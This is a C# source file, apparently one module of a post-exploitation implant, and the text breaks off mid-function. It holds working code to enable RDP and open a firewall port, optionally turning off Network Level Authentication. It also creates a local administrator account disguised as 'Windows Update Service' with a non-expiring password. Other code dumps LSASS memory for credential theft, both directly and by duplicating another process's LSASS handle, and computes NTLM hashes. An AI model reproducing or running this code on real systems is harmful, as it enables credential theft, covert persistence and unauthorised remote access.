using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using Microsoft.Win32;

namespace Kx7Qm
{
    /// <summary>Glutton-style post-exploitation presets implemented natively:
    /// rdp_query / open_rdp / add_user_admin / lsass_dump / login_as.</summary>
    public sealed class PresetsModule
    {
        private const uint GENERIC_WRITE = 0x40000000;
        private const uint CREATE_ALWAYS = 2;
        private const uint FILE_ATTRIBUTE_NORMAL = 0x80;
        private const uint PROCESS_QUERY_INFORMATION = 0x0400;
        private const uint PROCESS_VM_READ = 0x0010;
        private const uint SC_MANAGER_CONNECT = 0x0001;
        private const uint SERVICE_QUERY_STATUS = 0x0004;
        private const uint SERVICE_START = 0x0010;
        private const uint SERVICE_CHANGE_CONFIG = 0x0002;
        private const uint SERVICE_AUTO_START = 0x00000002;
        private const uint SERVICE_NO_CHANGE = 0xFFFFFFFF;
        private const uint SERVICE_RUNNING = 0x00000004;

        [StructLayout(LayoutKind.Sequential)]
        private struct SERVICE_STATUS
        {
            public uint dwServiceType;
            public uint dwCurrentState;
            public uint dwControlsAccepted;
            public uint dwWin32ExitCode;
            public uint dwServiceSpecificExitCode;
            public uint dwCheckPoint;
            public uint dwWaitHint;
        }

        [DllImport("advapi32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        private static extern IntPtr OpenSCManagerW(string machine, string database, uint access);
        [DllImport("advapi32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        private static extern IntPtr OpenServiceW(IntPtr scm, string name, uint access);
        [DllImport("advapi32.dll", SetLastError = true)]
        private static extern bool QueryServiceStatus(IntPtr svc, out SERVICE_STATUS status);
        [DllImport("advapi32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        private static extern bool ChangeServiceConfigW(IntPtr svc, uint serviceType, uint startType, uint errorControl, string binaryPath, string loadOrderGroup, IntPtr tagId, string dependencies, string serviceStartName, string password, string displayName);
        [DllImport("advapi32.dll", SetLastError = true)]
        private static extern bool StartServiceW(IntPtr svc, int argc, IntPtr argv);
        [DllImport("advapi32.dll", SetLastError = true)]
        private static extern bool CloseServiceHandle(IntPtr handle);

        [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        private static extern IntPtr CreateFileW(string path, uint access, uint share, IntPtr sa, uint disposition, uint flags, IntPtr template);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool CloseHandle(IntPtr h);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr OpenProcess(uint access, bool inherit, int pid);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool ReadProcessMemory(IntPtr hProcess, IntPtr baseAddr, byte[] buf, int size, out IntPtr read);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool WriteProcessMemory(IntPtr hProcess, IntPtr baseAddr, byte[] buf, int size, out IntPtr written);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr VirtualQueryEx(IntPtr hProcess, IntPtr addr, out MEMORY_BASIC_INFORMATION mbi, IntPtr length);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr GetCurrentProcess();
        [DllImport("kernel32.dll", CharSet = CharSet.Ansi, SetLastError = true)]
        private static extern IntPtr LoadLibraryA(string name);
        [DllImport("kernel32.dll", CharSet = CharSet.Ansi, SetLastError = true)]
        private static extern IntPtr GetProcAddress(IntPtr mod, string proc);
        [DllImport("kernel32.dll")]
        private static extern IntPtr LocalFree(IntPtr h);

        [DllImport("advapi32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        private static extern bool LogonUserW(string user, string domain, string password, int logonType, int provider, out IntPtr token);
        [DllImport("advapi32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        private static extern bool ConvertStringSidToSidW(string sid, out IntPtr psid);
        [DllImport("advapi32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        private static extern bool LookupAccountSidW(string system, IntPtr sid, StringBuilder name, ref uint nameLen, StringBuilder domain, ref uint domainLen, out int sidType);

        [DllImport("kernel32.dll")]
        private static extern IntPtr GetCurrentThread();
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern uint GetProcessId(IntPtr process);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool DuplicateHandle(IntPtr srcProc, IntPtr srcHandle, IntPtr dstProc, out IntPtr dstHandle, uint access, bool inherit, uint options);
        [DllImport("ntdll.dll")]
        private static extern int NtQuerySystemInformation(int infoClass, IntPtr buffer, int length, out int returnLength);
        [DllImport("ntdll.dll")]
        private static extern int NtQueryObject(IntPtr handle, int infoClass, IntPtr buffer, int length, out int returnLength);
        [DllImport("ntdll.dll")]
        private static extern int NtQueryInformationThread(IntPtr thread, int infoClass, IntPtr buffer, int length, out int returnLength);
        [DllImport("advapi32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        private static extern bool CreateProcessWithLogonW(string user, string domain, string password, uint logonFlags, string appPath, StringBuilder cmdLine, uint creationFlags, IntPtr env, string cwd, ref Win32.STARTUPINFO si, out Win32.PROCESS_INFORMATION pi);

        [DllImport("netapi32.dll", CharSet = CharSet.Unicode)]
        private static extern int NetUserAdd(string server, int level, ref USER_INFO_1 info, out uint parmErr);
        [DllImport("netapi32.dll", CharSet = CharSet.Unicode)]
        private static extern int NetLocalGroupAddMembers(string server, string group, int level, ref LOCALGROUP_MEMBERS_INFO_3 info, int count);

        [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
        private struct USER_INFO_1
        {
            public string name;
            public string password;
            public uint passwordAge;
            public uint priv;
            public string homeDir;
            public string comment;
            public uint flags;
            public string scriptPath;
        }

        [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
        private struct LOCALGROUP_MEMBERS_INFO_3
        {
            public string domainAndName;
        }

        [StructLayout(LayoutKind.Sequential)]
        private struct MEMORY_BASIC_INFORMATION
        {
            public IntPtr BaseAddress;
            public IntPtr AllocationBase;
            public uint AllocationProtect;
            public IntPtr RegionSize;
            public uint State;
            public uint Protect;
            public uint Type;
        }

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        private delegate bool MiniDumpWriteDumpDelegate(IntPtr hProcess, uint pid, IntPtr hFile, uint dumpType, IntPtr exceptionParam, IntPtr userStreamParam, IntPtr callbackParam);

        public object info(IDictionary<string, object> args)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            o["success"] = true;
            o["module"] = "presets";
            o["typeName"] = "PresetsModule";
            o["methods"] = new string[] { "info", "rdp_query", "open_rdp", "add_user_admin", "lsass_dump", "login_as" };
            o["presets"] = new string[] { "rdp_query", "open_rdp", "add_user_admin", "nanodump", "lsass_dump", "login_as" };
            o["supported"] = Environment.OSVersion.Platform == PlatformID.Win32NT;
            return o;
        }

        public object ntlm_hash(IDictionary<string, object> args)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            string text = Util.StrArg(args, new string[] { "password", "text", "value" }, "");
            byte[] h = Md4(Encoding.Unicode.GetBytes(text));
            StringBuilder sb = new StringBuilder();
            for (int i = 0; i < h.Length; i++) sb.Append(h[i].ToString("x2"));
            o["success"] = true;
            o["ntlm"] = sb.ToString();
            return o;
        }

        public object rdp_query(IDictionary<string, object> args) { return RdpQuery(args); }
        public object open_rdp(IDictionary<string, object> args) { return OpenRdp(args); }
        public object add_user_admin(IDictionary<string, object> args) { return AddUserAdmin(args); }
        public object lsass_dump(IDictionary<string, object> args) { return LsassDump(args); }
        public object login_as(IDictionary<string, object> args) { return LoginAs(args); }

        public object execute(IDictionary<string, object> args)
        {
            string op = Util.StrArg(args, new string[] { "preset", "operation", "op", "mode" }, "").Trim().ToLowerInvariant();
            if (op == "rdp_query") return RdpQuery(args);
            if (op == "open_rdp") return OpenRdp(args);
            if (op == "add_user_admin" || op == "adduser" || op == "useradd") return AddUserAdmin(args);
            if (op == "nanodump" || op == "lsass_dump" || op == "lsassdump") return LsassDump(args);
            if (op == "login_as" || op == "login-as" || op == "loginas") return LoginAs(args);
            Dictionary<string, object> o = new Dictionary<string, object>();
            o["success"] = false;
            o["error"] = "unsupported preset operation: " + op;
            o["message"] = o["error"];
            return o;
        }

        // ---- rdp_query / open_rdp ----
        private static int RegInt(RegistryKey root, string subkey, string value, int fallback)
        {
            try
            {
                using (RegistryKey k = root.OpenSubKey(subkey))
                {
                    if (k == null) return fallback;
                    object v = k.GetValue(value);
                    if (v == null) return fallback;
                    return Convert.ToInt32(v);
                }
            }
            catch (Exception) { return fallback; }
        }

        private static uint ServiceState(string name, out int win32Error)
        {
            win32Error = 0;
            IntPtr scm = OpenSCManagerW(null, null, SC_MANAGER_CONNECT);
            if (scm == IntPtr.Zero) { win32Error = Marshal.GetLastWin32Error(); return 0; }
            try
            {
                IntPtr svc = OpenServiceW(scm, name, SERVICE_QUERY_STATUS);
                if (svc == IntPtr.Zero) { win32Error = Marshal.GetLastWin32Error(); return 0; }
                try
                {
                    SERVICE_STATUS st;
                    if (!QueryServiceStatus(svc, out st)) { win32Error = Marshal.GetLastWin32Error(); return 0; }
                    return st.dwCurrentState;
                }
                finally { CloseServiceHandle(svc); }
            }
            finally { CloseServiceHandle(scm); }
        }

        private static string ServiceStateName(uint state)
        {
            switch (state)
            {
                case 1: return "stopped";
                case 2: return "start_pending";
                case 3: return "stop_pending";
                case 4: return "running";
                case 5: return "continue_pending";
                case 6: return "pause_pending";
                case 7: return "paused";
                default: return "unknown";
            }
        }

        private static object RdpQuery(IDictionary<string, object> args)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            try
            {
                const string tsKey = @"SYSTEM\CurrentControlSet\Control\Terminal Server";
                const string tcpKey = tsKey + @"\WinStations\RDP-Tcp";
                int deny = RegInt(Registry.LocalMachine, tsKey, "fDenyTSConnections", 1);
                int rdpPort = RegInt(Registry.LocalMachine, tcpKey, "PortNumber", 3389);
                int nla = RegInt(Registry.LocalMachine, tcpKey, "UserAuthentication", 1);
                int minEnc = RegInt(Registry.LocalMachine, tcpKey, "MinEncryptionLevel", 2);
                int secLayer = RegInt(Registry.LocalMachine, tcpKey, "SecurityLayer", 1);
                int enabled = RegInt(Registry.LocalMachine, tcpKey, "fEnableWinStation", 1);
                int err;
                uint svcState = ServiceState("TermService", out err);
                o["success"] = true;
                o["module"] = "presets";
                o["preset"] = "rdp_query";
                o["rdpEnabled"] = deny == 0 && enabled != 0;
                o["fDenyTSConnections"] = deny;
                o["fEnableWinStation"] = enabled;
                o["portNumber"] = rdpPort;
                o["userAuthentication"] = nla;
                o["minEncryptionLevel"] = minEnc;
                o["securityLayer"] = secLayer;
                o["termServiceState"] = ServiceStateName(svcState);
                o["termServiceStateCode"] = (int)svcState;
                o["output"] = "RDP enabled: " + (deny == 0 && enabled != 0 ? "Yes" : "No")
                    + ", port: " + rdpPort
                    + ", NLA: " + (nla != 0 ? "on" : "off")
                    + ", TermService: " + ServiceStateName(svcState);
                return o;
            }
            catch (Exception ex)
            {
                o["success"] = false;
                o["error"] = PostEx3Util.RootMessage(ex);
                return o;
            }
        }

        private static object OpenRdp(IDictionary<string, object> args)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            List<object> steps = new List<object>();
            List<object> errors = new List<object>();
            try
            {
                int port = (int)Util.LongArg(args, new string[] { "port", "rdpPort" }, 3389);
                bool disableNla = Util.BoolArg(args, new string[] { "disableNla", "disable_nla", "nla" }, false);
                const string tsKey = @"SYSTEM\CurrentControlSet\Control\Terminal Server";
                string tcpKey = tsKey + @"\WinStations\RDP-Tcp";
                bool changedPort = false;
                try
                {
                    using (RegistryKey k = Registry.LocalMachine.CreateSubKey(tsKey))
                    {
                        k.SetValue("fDenyTSConnections", 0, RegistryValueKind.DWord);
                    }
                    steps.Add("registry: fDenyTSConnections=0");
                }
                catch (Exception ex) { errors.Add("registry(ts): " + PostEx3Util.RootMessage(ex)); }
                try
                {
                    using (RegistryKey k = Registry.LocalMachine.CreateSubKey(tcpKey))
                    {
                        int oldPort = 3389;
                        object op = k.GetValue("PortNumber");
                        if (op != null) try { oldPort = Convert.ToInt32(op); } catch (Exception) { }
                        if (port > 0 && port != oldPort)
                        {
                            k.SetValue("PortNumber", port, RegistryValueKind.DWord);
                            changedPort = true;
                            steps.Add("registry: PortNumber=" + port);
                        }
                        if (disableNla)
                        {
                            k.SetValue("UserAuthentication", 0, RegistryValueKind.DWord);
                            steps.Add("registry: UserAuthentication=0");
                        }
                    }
                }
                catch (Exception ex) { errors.Add("registry(rdp-tcp): " + PostEx3Util.RootMessage(ex)); }

                // TermService auto-start + start
                IntPtr scm = OpenSCManagerW(null, null, SC_MANAGER_CONNECT);
                if (scm == IntPtr.Zero)
                {
                    errors.Add("OpenSCManager failed err=" + Marshal.GetLastWin32Error());
                }
                else
                {
                    try
                    {
                        IntPtr svc = OpenServiceW(scm, "TermService", SERVICE_CHANGE_CONFIG | SERVICE_START | SERVICE_QUERY_STATUS);
                        if (svc == IntPtr.Zero)
                        {
                            errors.Add("OpenService(TermService) failed err=" + Marshal.GetLastWin32Error());
                        }
                        else
                        {
                            try
                            {
                                if (ChangeServiceConfigW(svc, SERVICE_NO_CHANGE, SERVICE_AUTO_START, SERVICE_NO_CHANGE, null, null, IntPtr.Zero, null, null, null, null))
                                    steps.Add("service: TermService start=auto");
                                else
                                    errors.Add("ChangeServiceConfig failed err=" + Marshal.GetLastWin32Error());
                                if (StartServiceW(svc, 0, IntPtr.Zero))
                                    steps.Add("service: TermService started");
                                else
                                {
                                    int e = Marshal.GetLastWin32Error();
                                    if (e == 1056) steps.Add("service: TermService already running");
                                    else errors.Add("StartService(TermService) failed err=" + e);
                                }
                            }
                            finally { CloseServiceHandle(svc); }
                        }
                    }
                    finally { CloseServiceHandle(scm); }
                }

                // firewall rule
                try
                {
                    string fwCmd = "netsh advfirewall firewall add rule name=\"RDP-Custom\" dir=in action=allow protocol=TCP localport=" + port;
                    int code; byte[] outb; string ferr;
                    if (TokenCtx.RunCapture("cmd.exe /c " + fwCmd, null, 10000, out code, out outb, out ferr))
                    {
                        string txt = Util.DecodeAuto(outb);
                        if (code == 0) steps.Add("firewall: allow TCP " + port + " (RDP-Custom)");
                        else errors.Add("firewall netsh exit=" + code + " " + txt.Trim());
                    }
                    else errors.Add("firewall netsh failed: " + ferr);
                }
                catch (Exception ex) { errors.Add("firewall: " + PostEx3Util.RootMessage(ex)); }

                o["success"] = steps.Count > 0 && errors.Count == 0;
                o["module"] = "presets";
                o["preset"] = "open_rdp";
                o["port"] = port;
                o["portChanged"] = changedPort;
                o["steps"] = steps;
                o["errors"] = errors;
                o["log"] = string.Join("\n", ToStringArray(steps));
                if (errors.Count > 0) o["error"] = string.Join("; ", ToStringArray(errors));
                o["message"] = steps.Count > 0 ? "RDP enabled on port " + port : "open_rdp failed";
                return o;
            }
            catch (Exception ex)
            {
                o["success"] = false;
                o["error"] = PostEx3Util.RootMessage(ex);
                return o;
            }
        }

        private static string[] ToStringArray(List<object> list)
        {
            string[] r = new string[list.Count];
            for (int i = 0; i < list.Count; i++) r[i] = list[i] == null ? "" : list[i].ToString();
            return r;
        }

        // ---- add_user_admin ----
        private static string AdministratorsGroupName()
        {
            IntPtr sid = IntPtr.Zero;
            try
            {
                if (!ConvertStringSidToSidW("S-1-5-32-544", out sid) || sid == IntPtr.Zero) return "Administrators";
                StringBuilder name = new StringBuilder(256);
                StringBuilder domain = new StringBuilder(256);
                uint nl = 256, dl = 256;
                int type;
                if (LookupAccountSidW(null, sid, name, ref nl, domain, ref dl, out type))
                {
                    string n = name.ToString();
                    if (n.Length > 0) return n;
                }
            }
            catch (Exception) { }
            finally { if (sid != IntPtr.Zero) LocalFree(sid); }
            return "Administrators";
        }

        private static object AddUserAdmin(IDictionary<string, object> args)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            try
            {
                string user = Util.StrArg(args, new string[] { "username", "user", "name", "account" }, "").Trim();
                string pass = Util.StrArg(args, new string[] { "password", "pass", "pwd" }, "").Trim();
                if (user.Length == 0) { o["success"] = false; o["error"] = "username is required"; return o; }
                if (pass.Length == 0) { o["success"] = false; o["error"] = "password is required"; return o; }
                string group = Util.StrArg(args, new string[] { "group" }, "").Trim();
                if (group.Length == 0) group = AdministratorsGroupName();
                bool neverExpire = Util.BoolArg(args, new string[] { "neverExpire", "never_expire" }, true);
                string comment = Util.StrArg(args, new string[] { "comment", "description" }, "Windows Update Service");

                USER_INFO_1 info = new USER_INFO_1();
                info.name = user;
                info.password = pass;
                info.priv = 1; // USER_PRIV_USER
                info.homeDir = null;
                info.comment = comment;
                info.flags = 0x0001u | (neverExpire ? 0x10000u : 0u); // UF_SCRIPT | UF_DONT_EXPIRE_PASSWD
                info.scriptPath = null;
                uint parmErr;
                int rc = NetUserAdd(null, 1, ref info, out parmErr);
                o["module"] = "presets";
                o["preset"] = "add_user_admin";
                o["username"] = user;
                o["group"] = group;
                if (rc != 0 && rc != 2224) // NERR_UserExists = 2224
                {
                    o["success"] = false;
                    o["error"] = "NetUserAdd failed code=" + rc + " param=" + parmErr;
                    o["message"] = o["error"];
                    return o;
                }
                o["userCreated"] = rc == 0;
                o["userExists"] = rc == 2224;

                // add to local administrators (or supplied group)
                LOCALGROUP_MEMBERS_INFO_3 m = new LOCALGROUP_MEMBERS_INFO_3();
                m.domainAndName = user;
                int rc2 = NetLocalGroupAddMembers(null, group, 3, ref m, 1);
                o["groupAdded"] = rc2 == 0;
                o["groupAddCode"] = rc2;
                if (rc2 != 0 && rc2 != 1378) // ERROR_MEMBER_IN_ALIAS = 1378
                {
                    o["success"] = false;
                    o["error"] = "NetLocalGroupAddMembers failed code=" + rc2;
                    o["message"] = o["error"];
                    return o;
                }
                o["success"] = true;
                o["message"] = "user " + user + " added to " + group;
                return o;
            }
            catch (Exception ex)
            {
                o["success"] = false;
                o["error"] = PostEx3Util.RootMessage(ex);
                o["message"] = o["error"];
                return o;
            }
        }

        // ---- lsass_dump ----
        private static void EnableDebugPrivilege()
        {
            IntPtr procTok = IntPtr.Zero;
            if (Win32.OpenProcessToken(GetCurrentProcess(), Win32.TOKEN_ADJUST_PRIVILEGES | Win32.TOKEN_QUERY, out procTok) && procTok != IntPtr.Zero)
            {
                Win32.EnablePrivilege(procTok, "SeDebugPrivilege");
                CloseHandle(procTok);
            }
        }

        private static bool TryDirectDump(int pid, string path, uint dumpType, out string err)
        {
            err = "";
            IntPtr hProc = IntPtr.Zero, hFile = IntPtr.Zero;
            try
            {
                EnableDebugPrivilege();
                hProc = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, false, pid);
                if (hProc == IntPtr.Zero)
                {
                    err = "OpenProcess(" + pid + ") failed err=" + Marshal.GetLastWin32Error();
                    return false;
                }
                hFile = CreateFileW(path, GENERIC_WRITE, 0, IntPtr.Zero, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, IntPtr.Zero);
                if (hFile == IntPtr.Zero || hFile.ToInt64() == -1)
                {
                    err = "CreateFileW(" + path + ") failed err=" + Marshal.GetLastWin32Error();
                    return false;
                }
                IntPtr dbg = LoadLibraryA("dbghelp.dll");
                IntPtr fn = dbg != IntPtr.Zero ? GetProcAddress(dbg, "MiniDumpWriteDump") : IntPtr.Zero;
                if (fn == IntPtr.Zero)
                {
                    err = "dbghelp.dll!MiniDumpWriteDump not found";
                    return false;
                }
                MiniDumpWriteDumpDelegate dump = (MiniDumpWriteDumpDelegate)Marshal.GetDelegateForFunctionPointer(fn, typeof(MiniDumpWriteDumpDelegate));
                bool ok = dump(hProc, (uint)pid, hFile, dumpType, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero);
                if (!ok)
                {
                    err = "MiniDumpWriteDump failed err=" + Marshal.GetLastWin32Error();
                    try { File.Delete(path); } catch (Exception) { }
                    return false;
                }
                return true;
            }
            finally
            {
                if (hFile != IntPtr.Zero && hFile.ToInt64() != -1) CloseHandle(hFile);
                if (hProc != IntPtr.Zero) CloseHandle(hProc);
            }
        }

        private static int GetProcessTypeIndex()
        {
            IntPtr buf = IntPtr.Zero;
            int size = 0x1000;
            try
            {
                for (int tries = 0; tries < 8; tries++)
                {
                    if (buf != IntPtr.Zero) Marshal.FreeHGlobal(buf);
                    buf = Marshal.AllocHGlobal(size);
                    int ret;
                    int st = NtQueryObject(IntPtr.Zero, 3, buf, size, out ret);
                    if (st == 0) break;
                    uint u = (uint)st;
                    if (u == 0xC0000004u || u == 0x80000005u)
                    {
                        size = Math.Max(ret + 0x1000, size * 2);
                        if (tries == 7) return -1;
                        continue;
                    }
                    return -1;
                }
                if (buf == IntPtr.Zero) return -1;
                int ntypes = Marshal.ReadInt32(buf, 0);
                int off = IntPtr.Size == 8 ? 8 : 4;
                int structSize = IntPtr.Size == 8 ? 0x68 : 0x60;
                int typeIdxOff = IntPtr.Size == 8 ? 0x5A : 0x52;
                int bufPtrOff = IntPtr.Size == 8 ? 8 : 4;
                for (int i = 0; i < ntypes; i++)
                {
                    ushort len = (ushort)Marshal.ReadInt16(buf, off);
                    ushort max = (ushort)Marshal.ReadInt16(buf, off + 2);
                    IntPtr str = Marshal.ReadIntPtr(buf, off + bufPtrOff);
                    if (len > 0 && len < 512 && str != IntPtr.Zero)
                    {
                        string name = Marshal.PtrToStringUni(str, len / 2);
                        if (string.Equals(name, "Process", StringComparison.Ordinal))
                        {
                            return (int)Marshal.ReadByte(buf, off + typeIdxOff);
                        }
                    }
                    int align = (max + IntPtr.Size - 1) / IntPtr.Size * IntPtr.Size;
                    off += structSize + align;
                }
                return -1;
            }
            catch (Exception)
            {
                return -1;
            }
            finally
            {
                if (buf != IntPtr.Zero) Marshal.FreeHGlobal(buf);
            }
        }

        private static List<IntPtr> FindLsassProcessHandles(int lsassPid, int processTypeIndex)
        {
            List<IntPtr> outList = new List<IntPtr>();
            IntPtr buf = IntPtr.Zero;
            int size = 4 * 1024 * 1024;
            try
            {
                bool have = false;
                for (int tries = 0; tries < 8; tries++)
                {
                    if (buf != IntPtr.Zero) Marshal.FreeHGlobal(buf);
                    buf = Marshal.AllocHGlobal(size);
                    int ret;
                    int st = NtQuerySystemInformation(64, buf, size, out ret);
                    if (st == 0) { have = true; break; }
                    if ((uint)st == 0xC0000004u)
                    {
                        size = Math.Max(ret + 0x10000, size * 2);
                        continue;
                    }
                    return outList;
                }
                if (!have || buf == IntPtr.Zero) return outList;
                long count = IntPtr.Size == 8 ? Marshal.ReadInt64(buf, 0) : (long)Marshal.ReadInt32(buf, 0);
                int header = IntPtr.Size == 8 ? 16 : 8;
                int stride = IntPtr.Size == 8 ? 40 : 28;
                int pidOff = IntPtr.Size == 8 ? 8 : 4;
                int hvalOff = IntPtr.Size == 8 ? 16 : 8;
                int accOff = IntPtr.Size == 8 ? 24 : 12;
                int typeOff = IntPtr.Size == 8 ? 30 : 18;
                List<long> seen = new List<long>();
                for (long i = 0; i < count; i++)
                {
                    int off = header + (int)(i * stride);
                    long pid = IntPtr.Size == 8 ? Marshal.ReadInt64(buf, off + pidOff) : (long)Marshal.ReadInt32(buf, off + pidOff);
                    if (pid != lsassPid) continue;
                    ushort tidx = (ushort)Marshal.ReadInt16(buf, off + typeOff);
                    if (tidx != processTypeIndex) continue;
                    uint acc = (uint)Marshal.ReadInt32(buf, off + accOff);
                    if ((acc & 0x10u) == 0) continue; // PROCESS_VM_READ
                    if ((acc & (0x400u | 0x1000u)) == 0) continue; // QUERY_INFORMATION / LIMITED
                    long hval = IntPtr.Size == 8 ? Marshal.ReadInt64(buf, off + hvalOff) : (long)Marshal.ReadInt32(buf, off + hvalOff);
                    if (hval == 0 || hval == -1) continue;
                    if (seen.Contains(hval)) continue;
                    seen.Add(hval);
                    outList.Add(new IntPtr(hval));
                }
                return outList;
            }
            catch (Exception)
            {
                return outList;
            }
            finally
            {
                if (buf != IntPtr.Zero) Marshal.FreeHGlobal(buf);
            }
        }

        private static IntPtr GetCurrentTeb()
        {
            int size = IntPtr.Size == 8 ? 0x30 : 0x1C;
            IntPtr buf = Marshal.AllocHGlobal(size);
            try
            {
                int ret;
                int st = NtQueryInformationThread(GetCurrentThread(), 0, buf, size, out ret);
                if (st != 0) return IntPtr.Zero;
                return IntPtr.Size == 8 ? Marshal.ReadIntPtr(buf, 8) : Marshal.ReadIntPtr(buf, 4);
            }
            catch (Exception)
            {
                return IntPtr.Zero;
            }
            finally { Marshal.FreeHGlobal(buf); }
        }

        private static bool FileLooksLikeDump(string path)
        {
            try
            {
                FileInfo fi = new FileInfo(path);
                if (!fi.Exists || fi.Length < 0x100) return false;
                using (FileStream fs = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
                {
                    byte[] sig = new byte[4];
                    int n = fs.Read(sig, 0, 4);
                    return n == 4 && sig[0] == (byte)'M' && sig[1] == (byte)'D' && sig[2] == (byte)'M' && sig[3] == (byte)'P';
                }
            }
            catch (Exception) { return false; }
        }

        private static bool TryDumpWithHandle(IntPtr hProcess, int pid, string path, uint dumpType, out string err)
        {
            err = "";
            IntPtr hFile = IntPtr.Zero;
            try
            {
                hFile = CreateFileW(path, GENERIC_WRITE, 0, IntPtr.Zero, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, IntPtr.Zero);
                if (hFile == IntPtr.Zero || hFile.ToInt64() == -1)
                {
                    err = "CreateFileW(" + path + ") failed err=" + Marshal.GetLastWin32Error();
                    return false;
                }
                IntPtr dbg = LoadLibraryA("dbghelp.dll");
                IntPtr fn = dbg != IntPtr.Zero ? GetProcAddress(dbg, "MiniDumpWriteDump") : IntPtr.Zero;
                if (fn == IntPtr.Zero)
                {
                    err = "dbghelp.dll!MiniDumpWriteDump not found";
                    return false;
                }
                MiniDumpWriteDumpDelegate dump = (MiniDumpWriteDumpDelegate)Marshal.GetDelegateForFunctionPointer(fn, typeof(MiniDumpWriteDumpDelegate));
                bool ok = dump(hProcess, (uint)pid, hFile, dumpType, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero);
                if (!ok)
                {
                    err = "MiniDumpWriteDump failed err=" + Marshal.GetLastWin32Error();
                    try { File.Delete(path); } catch (Exception) { }
                    return false;
                }
                return true;
            }
            finally
            {
                if (hFile != IntPtr.Zero && hFile.ToInt64() != -1) CloseHandle(hFile);
            }
        }

        private struct HandleCandidate
        {
            public int OwnerPid;
            public long HandleValue;
        }

        private static List<HandleCandidate> FindCandidateProcessHandles(int lsassPid, int processTypeIndex)
        {
            List<HandleCandidate> list = new List<HandleCandidate>();
            IntPtr buf = IntPtr.Zero;
            int size = 4 * 1024 * 1024;
            try
            {
                bool have = false;
                for (int tries = 0; tries < 8; tries++)
                {
                    if (buf != IntPtr.Zero) Marshal.FreeHGlobal(buf);
                    buf = Marshal.AllocHGlobal(size);
                    int ret;
                    int st = NtQuerySystemInformation(64, buf, size, out ret);
                    if (st == 0) { have = true; break; }
                    if ((uint)st == 0xC0000004u)
                    {
                        size = Math.Max(ret + 0x10000, size * 2);
                        continue;
                    }
                    return list;
                }
                if (!have || buf == IntPtr.Zero) return list;
                long count = IntPtr.Size == 8 ? Marshal.ReadInt64(buf, 0) : (long)Marshal.ReadInt32(buf, 0);
                int header = IntPtr.Size == 8 ? 16 : 8;
                int stride = IntPtr.Size == 8 ? 40 : 28;
                int pidOff = IntPtr.Size == 8 ? 8 : 4;
                int hvalOff = IntPtr.Size == 8 ? 16 : 8;
                int accOff = IntPtr.Size == 8 ? 24 : 12;
                int typeOff = IntPtr.Size == 8 ? 30 : 18;
                int selfPid = Process.GetCurrentProcess().Id;
                List<long> seen = new List<long>();
                for (long i = 0; i < count; i++)
                {
                    int off = header + (int)(i * stride);
                    long ownerPid = IntPtr.Size == 8 ? Marshal.ReadInt64(buf, off + pidOff) : (long)Marshal.ReadInt32(buf, off + pidOff);
                    if (ownerPid <= 4 || ownerPid > 0x7FFFFFFF) continue;
                    if (ownerPid == lsassPid) continue;
                    ushort tidx = (ushort)Marshal.ReadInt16(buf, off + typeOff);
                    if (tidx != processTypeIndex) continue;
                    uint acc = (uint)Marshal.ReadInt32(buf, off + accOff);
                    if ((acc & 0x10u) == 0) continue; // PROCESS_VM_READ
                    if ((acc & (0x400u | 0x1000u)) == 0) continue;
                    long hval = IntPtr.Size == 8 ? Marshal.ReadInt64(buf, off + hvalOff) : (long)Marshal.ReadInt32(buf, off + hvalOff);
                    if (hval == 0 || hval == -1) continue;
                    long key = (ownerPid << 32) ^ hval;
                    if (seen.Contains(key)) continue;
                    seen.Add(key);
                    HandleCandidate c = new HandleCandidate();
                    c.OwnerPid = (int)ownerPid;
                    c.HandleValue = hval;
                    list.Add(c);
                    if (list.Count >= 20000) break;
                }
                return list;
            }
            catch (Exception)
            {
                return list;
            }
            finally
            {
                if (buf != IntPtr.Zero) Marshal.FreeHGlobal(buf);
            }
        }

        // Duplicate an existing privileged LSASS handle from another process (nanodump --duplicate).
        private static bool TryDuplicateDump(int lsassPid, string dumpPath, uint dumpType, out string err, out int candidates, out int attempts)
        {
            err = "";
            candidates = 0;
            attempts = 0;
            Dictionary<int, IntPtr> owners = new Dictionary<int, IntPtr>();
            try
            {
                EnableDebugPrivilege();
                int typeIndex = GetProcessTypeIndex();
                if (typeIndex <= 0)
                {
                    err = "failed to resolve Process object type index";
                    return false;
                }
                List<HandleCandidate> handles = FindCandidateProcessHandles(lsassPid, typeIndex);
                candidates = handles.Count;
                if (handles.Count == 0)
                {
                    err = "no candidate process handles found in other processes";
                    return false;
                }
                IntPtr self = Process.GetCurrentProcess().Handle;
                string lastDumpErr = "";
                for (int i = 0; i < handles.Count; i++)
                {
                    HandleCandidate c = handles[i];
                    attempts++;
                    IntPtr hOwner;
                    if (!owners.TryGetValue(c.OwnerPid, out hOwner))
                    {
